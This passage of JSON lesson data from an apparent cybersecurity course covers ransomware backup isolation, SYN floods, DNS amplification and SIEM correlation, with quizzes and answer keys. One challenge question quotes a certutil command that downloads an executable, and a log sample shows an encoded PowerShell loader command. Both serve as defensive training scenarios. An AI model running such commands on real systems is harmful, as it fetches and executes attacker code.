              "q": "Why do ransomware operators exfiltrate data before encrypting?",
              "o": [
                "Exfiltration generates the encryption keys",
                "Double extortion: paying no longer guarantees secrecy, so stolen data is leverage even against restored backups",
                "Encryption raises packet loss, so bulk data moves first",
                "Cyber-insurance policies require proof of data theft"
              ],
              "a": 1,
              "why": "Exfiltration-before-encryption converts 'we have backups' from a defense into half a defense; publication pressure remains.",
              "d": {
                "0": "Exfiltration generates no keys; encryption keys are local and wrapped with the operators' RSA key. The sequencing (steal, then encrypt) is business logic: two hostages, one negotiation.",
                "2": "Packet loss is irrelevant; exfiltration happens over the network's own allowed channels before encryption, deliberately, for leverage. Economic motive, not network mechanics.",
                "3": "Insurance may influence decisions but does not REQUIRE theft proof; and the option explains the tactic with paperwork instead of leverage. The leak site is the leverage."
              }
            },
            {
              "q": "Which backup design survives an attacker who obtained domain-admin rights?",
              "o": [
                "Nightly backups on a NAS joined to the same domain with cached domain credentials",
                "Offline or immutable copies under separate credentials, with scheduled restore tests",
                "Full backups to the same file server for the fastest restores",
                "Replication to a second site across the existing domain trust"
              ],
              "a": 1,
              "why": "Domain-admin compromise reaches anything the domain can authenticate to; isolation in credentials and connectivity is what backups need to be restorable.",
              "d": {
                "0": "Domain-joined NAS with cached domain credentials is exactly what the attacker reaches with domain admin; one credential away from re-encryption. The option restates the anti-pattern.",
                "2": "Same-server backups die with the server and offer no isolation; the fastest restore is also the first thing encrypted. Speed is not the property that survives.",
                "3": "Replication across the existing domain trust replicates the COMPROMISE too; the attacker's credentials traverse the same trust. Isolation must break the credential path, not extend it."
              }
            },
            {
              "q": "Your Linux file servers are in scope. From l1 linux: after a phishing compromise, an attacker added a public key to a service account's authorized_keys on one file server. During ransomware IR, why must the remediation include a full authorized_keys and cron sweep across every host; not just a password reset; and what does this reuse from the l1 lesson?",
              "o": [
                "SSH keys are only used for admin access, so sweeping user hosts is unnecessary",
                "Keys and cron entries are PERSISTENCE that outlives password changes; the l1 lesson's core observation about userdel leaving authorized_keys and crontabs behind applies here: reset credentials and the attacker walks back in through the key they planted, so the sweep must enumerate every trust artifact on every host",
                "Password resets invalidate SSH keys automatically on most distributions",
                "Cron jobs are re-created fresh at boot, so stale entries vanish on reboot"
              ],
              "a": 1,
              "why": "The l1 lesson established that account artifacts (keys in authorized_keys, crontabs, startup scripts) survive the account and credential changes around them; ransomware IR reuses that exact model; every host's trust artifacts are enumerated and swept during eradication, or the operator's quiet foothold survives the otherwise-perfect recovery.",
              "d": {
                "0": "Attackers plant keys wherever they gain ANY foothold; service accounts, deployment users, the keys were found on a file server in this very scenario. Restricting the sweep to 'admin' hosts is how footholds survive IR.",
                "2": "Password resets touch the password store only; authorized_keys is a separate trust mechanism checked before passwords are ever consulted. The l1 lesson's entire point was that these artifacts are independent.",
                "3": "Cron entries persist across reboots by design; they are files read by the scheduler at every boot, which is exactly why they make good persistence. Nothing vanishes at boot."
              }
            }
          ]
        },
        {
          "id": "ddos",
          "title": "DoS, DDoS & availability attacks",
          "mins": 10,
          "puzzle": {
            "q": "The artifact shows SYN_SENT at 61,204 against a 65,536 table limit, with 'SYN cookies: on'. A new engineer proposes 'raise the table limit to 262,144; four times the headroom.' The senior responds: 'That treats the symptom and buys seconds, not the fix.' Whose resource is actually being exhausted, who fills it, and why is the engineer's arithmetic technically correct yet operationally missing the point?",
            "hint": "Count who creates half-open entries: your server allocates, the attacker sends, and nobody completes. Whose budget grows with traffic?",
            "answer": "The half-open connection table is the SERVER's memory allocated per inbound SYN; the attacker spends almost nothing (spoofed SYNs) while the victim allocates state for each. Raising the limit does grant temporary headroom, but it multiplies the memory the attack can consume and delays, not prevents, exhaustion; SYN cookies are the actual fix because they allocate NO per-connection state, which the artifact already shows enabled. The asymmetry (attacker cost near zero, defender cost linear) is the economics any limit tweak cannot escape."
          },
          "analogy": {
            "model": "A SYN flood is a restaurant that seats every party that walks in and holds the table until they order: a prankster sends hundreds of fake 'parties' (spoofed sources) that take tables and never order, until genuine customers stand in the street.",
            "breaks": "A restaurant can ask hold-outs to leave; a server's half-open entries are held by PROTOCOL state against spoofed addresses, and 'asking them to leave' means timing out; which is exactly the resource the flood exhausts. And the analogy breaks at SYN cookies: no real restaurant can seat guests without recording anything about them, but a server can encode the handshake state into the reply itself; the stateless trick that has no physical-world equivalent."
          },
          "practice": {
            "worked": "Split the artifact's evidence into its two attacks: the TCP story; 41,208 flows from 198.51.100.0/24, SYN only, handshake never completes, SYN_SENT 61,204; is a SYN flood exhausting the half-open table, and 'SYN cookies: on' is the active countermeasure because cookies answer handshakes without state. The UDP story; 38,991 flows, src 1234 to dst 53; is DNS amplification: spoofed sources, small query in, large answer out toward the victim. Narrate which line of the mitigation block addresses which attack.",
            "step2": "The anycast scrubbing engages and SYN_SENT climbs past 65,536; legitimate clients start failing. You may change ONE thing at the origin. What, and why does it work where the table limit failed?",
            "step2sol": "Ensure SYN cookies are actually serving the flooded port/ VIP and verify upstream scrubbing filters spoofed SYNs before the origin; cookies decouple capacity from state (no per-connection allocation under flood), which is precisely the resource the attacker was consuming; a bigger table just buys the attacker more memory to eat.",
            "step3": "The SYN flood is absorbed. The amplification persists. Finish the mitigation: for (a) your own resolvers, (b) your edge, (c) the internet community; state the control and what it removes from the attack chain.",
            "step3sol": "(a) Response-rate limiting (RRL) on your resolvers shrinks your servers' participation as amplifiers. (b) Edge filtering/rate-limiting of spoofed-source UDP-53 flows plus upstream scrubbing removes the traffic before the origin. (c) BCP 38 egress anti-spoofing deployed network-wide (including your own AS) breaks the spoofing that makes amplification possible; the community-level fix, and the reason your egress config matters to strangers.",
            "blank": "Blank slate: your e-commerce site suffered a 2-hour outage from a mixed SYN-plus-DNS-amplification event. Write the readiness plan; the mitigation architecture (absorb/filter/stateless layers), the runbook with the upstream activation path, and the quarterly exercise; that turns the next event into a non-event, with the alert thresholds that trigger each layer."
          },
          "critique": {
            "brief": "A teammate implements this 'DDoS protection' at the edge. Small floods bounce off; the real event still lands. Find the conceptual flaw.",
            "code": "# edge protection (perimeter router)\nrate-limit all udp to 100 Mbps\nrate-limit all tcp-syn to 200 Mbps\n<span class=\"err\">allow tcp any any eq 443   # business traffic, unlimited</span>\n# comment: \"rate limits on the noisy protocols, business ports stay fast\"",
            "fix": "The flaw is that the volumetric attack ARRIVES on the business ports: 443 is exactly where floods and application-layer floods ride, and an unlimited allow means the attacker's traffic enters at line rate while your rate limits 'protect' protocols nobody attacked. The broken assumption is that attack traffic is separable by protocol from business traffic. Fix: rate-limit and filter per-destination and per-source behavior (SYN rate per source, anomaly thresholds), and push absorption to anycast/scrubbing upstream; the edge router alone was never the right layer for volumetric defense."
          },
          "intro": "<p>A <strong>DoS</strong> (Denial of Service) or <strong>DDoS</strong> (Distributed DoS) attack floods a target to knock it offline (breaking availability). Attacks come in three flavors: <strong>volumetric</strong> (clogging your bandwidth pipe), <strong>protocol</strong> (exhausting connection tables like a SYN flood), and <strong>application-layer</strong> (overloading expensive web/database endpoints).</p>",
          "explain": "<div class=\"explain\"><h4>Three classes of DDoS attacks</h4><ul><li><strong>Volumetric floods</strong>: huge bandwidth (often using <strong>amplification</strong> via open DNS, NTP, or Memcached servers where a tiny spoofed request triggers a massive reply to the victim).</li><li><strong>Protocol / state-exhaustion attacks</strong>: like a <strong>SYN flood</strong>, sending thousands of half-open TCP handshakes to fill the server's connection table. <strong>SYN cookies</strong> defend against this by not allocating memory until the client finishes the handshake.</li><li><strong>Application-layer (Layer 7) attacks</strong>: low-volume HTTP requests targeting slow pages (like search or login) so the server runs out of CPU or database connections.</li></ul><h4>Where to absorb a flood</h4><p>If an attacker sends 40 Gbps down your 1 Gbps internet link, rate-limiting on your own office router will not help because your upstream pipe is already full. Volumetric floods must be absorbed <strong>upstream</strong> by an ISP scrubber or Anycast CDN/DDoS provider.</p><h4>Common traps</h4><ul><li>Never disable SYN cookies during a SYN flood, and avoid blunt rate limits that drop all UDP/TCP globally and lock out legitimate traffic.</li></ul></div>",
          "simple": {
            "title": "Absorb upstream",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"140\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">FLOOD</text><line x1=\"220\" y1=\"70\" x2=\"280\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"280,70 270,65 270,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"280\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"360\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"14\">SCRUB</text><line x1=\"440\" y1=\"70\" x2=\"500\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"500,70 490,65 490,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"500\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"580\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">ORIGIN</text></svg>"
          },
          "artifact": {
            "caption": "edge: netflow + conntrack during incident",
            "type": "table",
            "body": "# netflow top talkers, 60s window 09:14-09:15\nsrc                proto  flows    note\n<span class=\"err\">198.51.100.0/24    tcp    41,208   SYN only, handshake never completes</span>\n203.0.113.0/24     udp    38,991   src 1234 -&gt; dst 53 (DNS amplification)\n\n# conntrack table\nSYN_SENT    61,204   <span class=\"err\"># approaching table limit 65,536</span>\nESTABLISHED  3,118\n\n# mitigation state\nSYN cookies: on    anycast /24: advertised    scrubbing RTT: 12ms",
            "notes": "<p><span class=\"an\">Read</span>The TCP story is a <strong>SYN flood filling the half-open table</strong>; SYN cookies help because they keep no per-connection state. The UDP story is DNS amplification: spoofed sources, small query in, large answer out toward the victim.</p>"
          },
          "diagram": {
            "title": "Scrubbing before origin",
            "svg": "<svg viewBox=\"0 0 720 180\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"20\" y=\"55\" width=\"170\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"105\" y=\"82\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">botnet / amplifiers</text><text x=\"105\" y=\"100\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">udp 53, 123 reflection</text><line x1=\"190\" y1=\"90\" x2=\"250\" y2=\"90\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"250,90 240,85 240,95\" fill=\"hsl(217 32% 30%)\"/><rect x=\"250\" y=\"55\" width=\"170\" height=\"70\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"335\" y=\"82\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">anycast scrubbing</text><text x=\"335\" y=\"100\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">filter + rate limit</text><line x1=\"420\" y1=\"90\" x2=\"480\" y2=\"90\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"480,90 470,85 470,95\" fill=\"hsl(217 32% 30%)\"/><rect x=\"480\" y=\"55\" width=\"150\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"555\" y=\"82\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">origin (VIP /24)</text><text x=\"555\" y=\"100\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">SYN cookies on</text></svg>"
          },
          "recall": "DDoS hits bandwidth (volumetric), state tables (protocol/SYN flood), or app CPU (L7). Absorb big floods upstream with a CDN/scrubber and keep SYN cookies on.",
          "quiz": [
            {
              "q": "SYN_SENT sits at 61,204 against a 65,536 limit. What breaks first, and which artifact line shows the countermeasure is already active?",
              "o": [
                "Router memory; the line 'scrubbing RTT: 12ms'",
                "The half-open connection table; new legitimate connections are refused; the line 'SYN cookies: on'",
                "The DNS resolver; the line 'anycast /24: advertised'",
                "Upstream bandwidth; the line 'ESTABLISHED 3,118'"
              ],
              "a": 1,
              "why": "SYN floods exhaust the state table; SYN cookies answer handshakes statelessly, keeping capacity for legitimate traffic.",
              "d": {
                "0": "Router memory is not the artifact's constraint; the table count with its explicit limit is, and scrubbing RTT is a latency metric, not a countermeasure confirmation. Read the mitigation block as three separate lines.",
                "2": "The DNS resolver is the UDP story; the SYN_SENT line belongs to the TCP story; and anycast advertisement is an absorption PREPARATION, not the active defense for half-open exhaustion.",
                "3": "ESTABLISHED 3,118 is just the legitimate background traffic; it neither breaks nor defends anything, and upstream bandwidth is not the artifact's binding constraint. The limit is stated in the line itself."
              }
            },
            {
              "q": "Why is DNS amplification attractive to attackers?",
              "o": [
                "DNS resolvers always respond over TCP, multiplying the traffic",
                "Open resolvers reply to a spoofed source with responses many times larger than the query, multiplying botnet output",
                "DNS traffic bypasses rate limiting by protocol design",
                "Amplification floods cannot be filtered at network edges"
              ],
              "a": 1,
              "why": "The asymmetry (small query, large response) plus spoofing turns each bot packet into many bytes at the victim; BCP 38 anti-spoofing and response-rate limiting blunt it.",
              "d": {
                "0": "DNS resolvers respond over UDP with TCP fallback only for truncation; the amplification economy depends on cheap UDP replies, and 'always TCP' would eliminate the attack the artifact shows happening.",
                "2": "DNS does not bypass rate limiting by design; per-source rate limits and RRL work; the attack's economy is the AMPLIFICATION ratio, not a protocol exemption.",
                "3": "Amplification floods absolutely can be filtered; the artifact's own mitigation block shows filtering in place, and BCP 38 plus RRL are the standard controls. 'Cannot' is false on its face."
              }
            },
            {
              "q": "Your ISP offers to blackhole the attacked /32. What is the trade-off?",
              "o": [
                "Blackholing filters only the attacking prefixes and leaves legitimate traffic intact",
                "Blackholing drops ALL traffic to that destination; availability is lost along with the attack",
                "Blackholing requires SYN cookies enabled at the origin first",
                "Blackholing only works against UDP floods"
              ],
              "a": 1,
              "why": "A blackhole is a blunt availability trade: the attack stops mattering because nothing gets through. Prefer scrubbing when uptime matters.",
              "d": {
                "0": "Blackholing does not filter selectively; it withdraws the destination route entirely, dropping everything including customers. The option describes scrubbing, which is the alternative.",
                "2": "SYN cookies are a stateless-handshake mechanism unrelated to route withdrawal; no ordering requirement links them. The option invents a dependency.",
                "3": "Blackholing works against ANY traffic to the withdrawn prefix, UDP included; and the option's protocol claim has no mechanism behind it. Blackholing's cost is indiscriminate by definition."
              }
            },
            {
              "q": "The artifact's SYN_SENT table is the conntrack state you met in the netsec firewall lesson; the same table whose ESTABLISHED entries admit reply traffic portlessly. Connect the two lessons: why does the stateful firewall design that makes your ESTABLISHED rule so effective ALSO make SYN floods so damaging?",
              "o": [
                "They are unrelated mechanisms that happen to share a name",
                "Both follow from the same trade: conntrack remembers every half-open handshake so replies need no rules; that memory is per-connection SERVER-side state, and a flood of uncompleted handshakes fills exactly the memory the stateful design spends on convenience",
                "Stateful firewalls prevent SYN floods automatically, which is why the artifact's table is full",
                "The ESTABLISHED rule causes SYN_SENT growth by keeping old entries alive"
              ],
              "a": 1,
              "why": "Statefulness is a memory-for-convenience trade: remembering flows means every SYN, legitimate or spoofed, allocates state. The same property that lets one portless rule admit all replies makes the half-open table the flood's target; and SYN cookies are the stateless fallback that the firewall lesson's design implicitly relies on under attack.",
              "d": {
                "0": "It is literally the same table; conntrack; visible in both lessons' artifacts. The question asks you to trace ONE design trade across two lessons, not to compare unrelated mechanisms.",
                "2": "The artifact shows the opposite: the table is FULL under flood, so statefulness did not prevent it; and prevention is not what state tracking does. Match the claim to the artifact.",
                "3": "SYN_SENT entries are the NEW, uncompleted handshakes; the opposite of aged ESTABLISHED entries, and the ESTABLISHED rule does not create new half-open state. Direction and lifecycle both point the other way."
              }
            }
          ]
        }
      ],
      "challenge": [
        {
          "q": "EDR alerts certutil.exe -urlcache -f http://185.x/psh.exe launched from an archive on a marketing laptop. Classification and next step?",
          "o": [
            "Worm; quarantine the subnet immediately",
            "LOLBin-based loader fetch; investigate the parent process and persistence before wiping",
            "Trojan; restore the host from last night's backup",
            "False positive; certutil is an administrator tool only"
          ],
          "a": 1,
          "why": "certutil downloading executables is a classic LOLBin loader pattern; chain analysis (parent, persistence, egress) comes before reimaging.",
          "d": {
            "0": "certutil downloading a payload with no user interaction is not worm behavior; worms self-propagate to new hosts, and nothing here spreads. Quarantining the subnet treats one laptop like an outbreak.",
            "2": "Restoring from backup is a REMEDIATION for confirmed compromise; it destroys the chain evidence (parent process, persistence, egress) before the investigation the question asks for, and 'trojan' is not even the right class for a loader fetch.",
            "3": "certutil's administrator uses are legitimate, which is exactly why it is a LOLBin; 'admin tool only' mistakes the tool's popularity among admins for exclusivity. The parent process and the URL decide."
          }
        },
        {
          "q": "A wire-transfer request shows clean authentication and asks for urgency. What have the headers proven, and what catches this?",
          "ctx": "spf=pass dkim=pass dmarc=pass header.from=ceo.corp.io\nReply-To: ceo.office.mail@corp-hq-finance.co",
          "o": [
            "Authentication proves the CEO sent it; process the wire",
            "Authentication proves the domain authorized the sender, not the request's legitimacy; verify out-of-band via a known contact",
            "DMARC p=reject would have blocked this message",
            "Passing DKIM proves the body was not modified"
          ],
          "a": 1,
          "why": "BEC lives inside legitimate authentication; process controls (out-of-band verification) are the only control aimed at the request itself.",
          "d": {
            "0": "Passing authentication proves the domain authorized the sender; not that the CEO composed the message. 'Process the wire' skips the only control aimed at the request itself.",
            "2": "p=reject acts on ALIGNMENT failures for the domain's own mail; this message passes cleanly, so a stricter policy touches nothing here. The BEC rides the passing case by design.",
            "3": "DKIM does prove body integrity since signing; which is irrelevant: the body is genuinely from the (compromised or spoofed-permitted) sender. Integrity of a fraudulent request is still fraud."
          }
        },
        {
          "q": "Ransomware hits at 02:00. Your backup is last night's copy on a domain-joined NAS with cached domain credentials, and the attacker still holds the domain. Restore plan?",
          "o": [
            "Restore in place after resetting one administrator password",
            "Isolate: restore to a clean segment, verify backup integrity, rotate all credentials including KRBTGT before rejoining the domain",
            "Pay the ransom to obtain the decryptor first",
            "Restore from the NAS directly since it replicated all night"
          ],
          "a": 1,
          "why": "Held domain credentials and a domain-joined backup mean re-encryption is one credential away; isolation plus full credential rotation is the durable order.",
          "d": {
            "0": "Resetting one administrator password leaves the rest of the domain credential estate compromised; the attacker's DA access reaches krbtgt hashes and service secrets. One rotation is not containment.",
            "2": "Paying converts a technical incident into a commercial one with no guarantee; and it does nothing about the standing access that makes restore-in-place re-encryptable. The durable order is isolation and rotation.",
            "3": "The NAS replicated under the attacker's domain credentials all night; its copies are as reachable as the originals, and possibly pre-staged for re-encryption. Replication is not isolation."
          }
        },
        {
          "q": "Mirror-port capture shows 40,000 flows per second of 'udp src 198.51.100.7:53 dst 10.0.0.5:41000 len 4092' toward one VIP. Attack and first mitigation?",
          "o": [
            "SYN flood; enable SYN cookies at the load balancer",
            "DNS amplification reflection; filter/rate-limit spoofed source-port-53 traffic and engage upstream scrubbing",
            "Slowloris; raise connection timeouts",
            "DNS cache poisoning; enable DNSSEC validation"
          ],
          "a": 1,
          "why": "Unsolicited large UDP replies from port 53 are reflection/amplification signatures; anti-spoof filtering and upstream scrubbing act before the VIP does.",
          "d": {
            "0": "SYN cookies are for half-open TCP exhaustion; this is unsolicited UDP traffic on port 53, a different mechanism entirely. Match the countermeasure to the protocol and pattern.",
            "2": "Slowloris is a slow HTTP request attack holding connections; the artifact shows 40,000 UDP flows per second, a volumetric reflection signature. Wrong class, wrong layer.",
            "3": "DNS cache poisoning corrupts resolver ANSWERS for clients; nothing here touches cache integrity; it is reflection volume aimed at a VIP. Different attack, different fix."
          }
        },
        {
          "q": "Post-ransomware RCA: initial access was an unpatched VPN CVE, no MFA on the concentrator. Which two actions most reduce recurrence?",
          "o": [
            "More SIEM dashboards and a weekly security newsletter",
            "A patch SLA on edge devices plus phishing-resistant MFA on VPN access",
            "A new EDR contract and an annual penetration test",
            "Disabling split tunneling and raising account lockout thresholds"
          ],
          "a": 1,
          "why": "Close the actual entry vector (unpatched edge + single factor); dashboards, contracts and lockout tweaks do not touch it.",
          "d": {
            "0": "Dashboards and newsletters are awareness artifacts; they touch neither the patch SLA on the edge device nor the missing second factor, which the RCA named as the actual entry path.",
            "2": "A new EDR contract and an annual pentest add detection and periodic assurance; valuable, but neither closes the unpatched VPN CVE or the single-factor concentrator the incident used.",
            "3": "Split tunneling and lockout thresholds are client-side and password-policy knobs; the entry vector was the edge device's missing patch and MFA. Re-read the RCA's root cause before budgeting."
          }
        }
      ]
    },
    {
      "id": "secops",
      "title": "Security Operations & Incident Response",
      "code": "SOC",
      "skill": "Read a SIEM correlation or alert queue, prioritize by impact and confidence, and run the NIST 800-61 phases and playbook metrics in order.",
      "blurb": "Log pipelines, triage decisions, the IR lifecycle and playbooks that measure themselves.",
      "tags": "siem logging correlation triage soc alerts nist 800-61 incident response containment eradication playbook soar mtta mttr",
      "subs": [
        {
          "id": "siem",
          "title": "Logging & SIEM fundamentals",
          "mins": 11,
          "puzzle": {
            "q": "The artifact's correlated view shows 4688 (process), 4624 (logon), and fw:allow (firewall) on WS-4412 within 7 seconds; a clean detection. Then the firewall team swaps their logging to a new appliance whose clock runs 20 minutes fast, and the correlation rule silently stops firing. No error appears anywhere; the dashboard stays green. What property of the pipeline broke, and why does 'the logs still arrive' miss it?",
            "hint": "Correlation is a claim about TIME as much as about fields; check what the new appliance's clock does to the seven-second window.",
            "answer": "Cross-source time alignment broke: the rule matches events within a 7-second window on normalized timestamps, and a 20-minute skew scatters one incident's events across windows that never overlap, so the correlation finds nothing; while every source still delivers logs and every health metric stays green. 'Logs arrive' measures transport; detection needs comparable clocks, which is why NTP discipline and skew monitoring are detection controls, not ops niceties."
          },
          "analogy": {
            "model": "A SIEM is an air-traffic control room: every radar, radio and flight plan feeds one table, and the controller's skill is noticing that these three blips, in this airspace, in this minute, form one aircraft doing something odd.",
            "breaks": "ATC gear is certified and clocked to national standards; a SIEM ingests whatever clocks and formats the estate happens to have, so 'one table' is an illusion maintained by parsing and NTP; a skewed source is a radar showing ghosts offset in time. And controllers see REAL aircraft; a SIEM sees only the events sources chose to emit; coverage holes are silent by nature, which the analogy's always-on radar hides."
          },
          "practice": {
            "worked": "Read the artifact's correlation as the detection engineer who wrote it: source 1, 4688 process create with a base64 -enc command line; the process story; source 2, 4624 logon type 3 for rlee; the identity story; source 3, fw allow to 185.220.101.44:443; the egress story. All on WS-4412 within 7 seconds. Narrate what each source contributes that the others cannot, and which single missing source would weaken the story most.",
            "step2": "You may onboard ONE new source this sprint, from: DHCP audit logs, badge-reader data, DNS query logs, or server EDR process telemetry. Choose for maximum ransomware-detection value and justify in one sentence.",
            "step2sol": "Server EDR process telemetry; ransomware's preparation phase (shadow-copy deletion, mass file operations, LOLBins) happens ON SERVERS, and the lesson's exam trap names exactly this gap: without server-side process and file telemetry, detection starts at encryption. DNS would help with beacon resolution; DHCP and badge data are context, not detection.",
            "step3": "Server EDR is onboarding. Finish the coverage review: for (a) retention of identity logs, (b) parsing coverage, (c) clock discipline; state the standard you set and the failure each prevents.",
            "step3sol": "(a) Hot 30-90 days, cold a year or more for identity events; investigations reach back further than you expect, and credential attacks are often discovered late. (b) Parse coverage monitored like an SLO; an unparsed source is invisible to detection no matter how loudly it logs. (c) NTP everywhere plus a skew alert; silent clock drift breaks time-window correlation exactly like the puzzle's 20-minute appliance.",
            "blank": "Blank slate: you inherit a SIEM ingesting 40 sources, of which 6 parse correctly, with no source inventory. Write the stabilization plan; the inventory method, the triage that ranks sources by detection value, and the pipeline health dashboard (which metrics, which thresholds); that turns 'we ingest everything' into 'we detect reliably', with the two metrics you report monthly."
          },
          "critique": {
            "brief": "A teammate writes this pipeline health check and puts it on the ops dashboard. It stays green during the exact outage the lesson warns about. Find the conceptual flaw.",
            "code": "# pipeline health check (cron, every 5 min)\nfor src in sources:\n    n = count(events_last_5m(src))\n    if n == 0:\n        alert(f\"{src} silent\")\n# comment: \"any silent source pages us immediately\"",
            "fix": "The flaw is the zero-or-nothing threshold: a source that slows to a trickle (a failing agent, a parser dropping 95% of events, a clock-skewed feed arriving late) passes the check forever while its detection value quietly dies. The broken assumption is that pipeline health is binary. Fix: alert on rate DEVIATION from each source's learned baseline (including per-host breakdown for multi-host sources), track parse-failure rates, and compare last-event AGE against the source's expected cadence."
          },
          "intro": "<p>A <strong>SIEM</strong> (Security Information and Event Management) collects logs from servers, firewalls, endpoints, and cloud apps into one searchable place. Its real power is <strong>normalization</strong> (consistent field names) and <strong>correlation</strong> (linking a Windows process event, a logon event, and a firewall connection on the same host within seconds).</p>",
          "explain": "<div class=\"explain\"><h4>The four jobs of a SIEM</h4><ol><li><strong>Centralize</strong>: pull logs off endpoints quickly so an attacker cannot wipe them locally.</li><li><strong>Normalize</strong>: turn messy vendor formats into common fields (like <code>src_ip</code>, <code>user</code>, <code>host</code>, <code>timestamp</code>) so one query searches everything.</li><li><strong>Correlate</strong>: connect weak individual signals into one high-confidence alert (for example, Event 4688 encoded PowerShell + Event 4624 logon + outbound firewall allow on <code>WS-4412</code>).</li><li><strong>Retain</strong>: keep recent logs in fast 'hot' storage (say 90 days) and older logs in cheaper 'cold' archive (1 year+) for compliance and investigations.</li></ol><h4>Two prerequisites every SIEM needs</h4><ul><li><strong>Synced clocks (NTP / UTC)</strong>: if one server's clock is off by 15 minutes, cross-source timelines break.</li><li><strong>Pipeline health monitoring</strong>: if a log collector silently stops sending events, you go blind with zero alerts.</li></ul><h4>Common traps</h4><ul><li>Checking only whether total event count equals zero misses a single critical log source (like a Domain Controller) going silent while other hosts keep logging.</li></ul></div>",
          "simple": {
            "title": "Correlate sources",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"140\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">LOGS</text><line x1=\"220\" y1=\"70\" x2=\"280\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"280,70 270,65 270,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"280\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"360\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"14\">SIEM</text><line x1=\"440\" y1=\"70\" x2=\"500\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"500,70 490,65 490,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"500\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"580\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">ALERT</text></svg>"
          },
          "artifact": {
            "caption": "pipeline overview + correlated event view",
            "type": "log",
            "body": "# pipeline: endpoints -&gt; collector -&gt; SIEM (hot 90d / cold 1y)\n\n# SIEM normalized view (excerpt)\n2026-12-24T03:11:02Z  host=WS-4412  win:4688  proc=powershell.exe\n  cmdline=powershell.exe -enc <span class=\"hl\">SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAI...</span>\n2026-12-24T03:11:04Z  host=WS-4412  win:4624  logon_type=3  user=rlee\n2026-12-24T03:11:09Z  host=WS-4412  fw:allow  dst=185.220.101.44:443\n<span class=\"cm\"># one host, 7 seconds, three sources correlated on normalized fields</span>",
            "notes": "<p><span class=\"an\">Read</span>Three sources line up on one host inside 7 seconds; process creation, a network logon, an outbound flow to a suspicious IP. That correlation <strong>is</strong> the SIEM's job; no single log tells the story. <code>-enc</code> marks a base64-encoded PowerShell command; decode it, don't ignore it.</p>"
          },
          "diagram": {
            "title": "From raw logs to detection",
            "svg": "<svg viewBox=\"0 0 720 220\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"20\" y=\"20\" width=\"170\" height=\"36\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"105\" y=\"43\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">endpoints (4624/4688)</text><rect x=\"20\" y=\"90\" width=\"170\" height=\"36\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"105\" y=\"113\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">network (fw, Zeek)</text><rect x=\"20\" y=\"160\" width=\"170\" height=\"36\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"105\" y=\"183\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">cloud (audit logs)</text><line x1=\"190\" y1=\"38\" x2=\"250\" y2=\"95\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"250,95 241,88 240,98\" fill=\"hsl(217 32% 30%)\"/><line x1=\"190\" y1=\"108\" x2=\"250\" y2=\"108\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"250,108 240,103 240,113\" fill=\"hsl(217 32% 30%)\"/><line x1=\"190\" y1=\"178\" x2=\"250\" y2=\"120\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"250,120 240,122 245,112\" fill=\"hsl(217 32% 30%)\"/><rect x=\"250\" y=\"75\" width=\"140\" 